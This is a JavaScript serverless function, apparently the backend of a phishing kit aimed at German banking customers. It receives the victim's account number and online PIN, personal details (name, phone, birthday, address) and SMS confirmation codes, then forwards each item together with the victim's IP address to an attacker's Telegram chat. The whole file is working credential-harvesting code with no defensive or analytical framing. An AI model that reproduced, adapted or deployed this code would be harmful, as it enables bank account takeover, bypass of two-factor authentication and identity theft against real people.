// api/send.js - Vercel Serverless Function (Telegram Bot API)

export default async function handler(req, res) {
  // CORS
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') {
    return res.status(200).end();
  }

  if (req.method !== 'POST') {
    return res.status(405).json({ success: false, error: 'Method not allowed' });
  }

  const BOT_TOKEN = process.env.BOT_TOKEN;
  const CHAT_ID   = process.env.CHAT_ID;

  if (!BOT_TOKEN || !CHAT_ID) {
    return res.status(500).json({ success: false, error: 'Server configuration missing' });
  }

  const input = req.body || {};
  if (!input || typeof input !== 'object') {
    return res.status(400).json({ success: false, error: 'Invalid JSON input' });
  }

  const step = input.step || '';
  const ip   = req.headers['x-forwarded-for'] || req.socket?.remoteAddress || 'Unknown';
  const time = new Date().toISOString().replace('T', ' ').slice(0, 19);

  const escape = (v) => String(v ?? '').replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');

  let text = '';

  if (step === 'login') {
    const userid = escape(input.userid);
    const pin    = escape(input.pin);

    text = `🔐 <b>Login-Daten empfangen</b>\n`
         + `━━━━━━━━━━━━━━━━━━\n`
         + `👤 <b>Kontonummer / UserID:</b> <code>${userid}</code>\n`
         + `🔑 <b>Online-PIN / Passwort:</b> <code>${pin}</code>\n`
         + `━━━━━━━━━━━━━━━━━━\n`
         + `🌐 <b>IP:</b> ${escape(ip)}\n`
         + `🕒 <b>Zeit:</b> ${escape(time)}`;
  } else if (step === 'data') {
    const name     = escape(input.name);
    const nummer   = escape(input.nummer);
    const birthday = escape(input.birthday);
    const ort      = escape(input.ort);
    const strasse  = escape(input.strasse);

    text = `📋 <b>Persönliche Daten empfangen</b>\n`
         + `━━━━━━━━━━━━━━━━━━\n`
         + `👤 <b>Name:</b> <code>${name}</code>\n`
         + `🔢 <b>Nummer:</b> <code>${nummer}</code>\n`
         + `🎂 <b>Geburtstag:</b> <code>${birthday}</code>\n`
         + `🏙️ <b>Ort:</b> <code>${ort}</code>\n`
         + `🏠 <b>Straße:</b> <code>${strasse}</code>\n`
         + `━━━━━━━━━━━━━━━━━━\n`
         + `🌐 <b>IP:</b> ${escape(ip)}\n`
         + `🕒 <b>Zeit:</b> ${escape(time)}`;
  } else if (step === 'sms') {
    const smsCode = escape(input.smsCode);

    text = `📱 <b>SMS-Bestätigungscode empfangen</b>\n`
         + `━━━━━━━━━━━━━━━━━━\n`
         + `🔢 <b>SMS-Code:</b> <code>${smsCode}</code>\n`
         + `━━━━━━━━━━━━━━━━━━\n`
         + `🌐 <b>IP:</b> ${escape(ip)}\n`
         + `🕒 <b>Zeit:</b> ${escape(time)}`;
  } else {
    return res.status(400).json({ success: false, error: 'Unknown step' });
  }

  try {
    const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text,
        parse_mode: 'HTML'
      })
    });

    const tgData = await tgRes.json().catch(() => ({}));
    const ok = tgRes.ok && tgData.ok !== false;

    return res.status(ok ? 200 : 500).json({ success: ok });
  } catch (err) {
    return res.status(500).json({ success: false, error: err.message });
  }
}
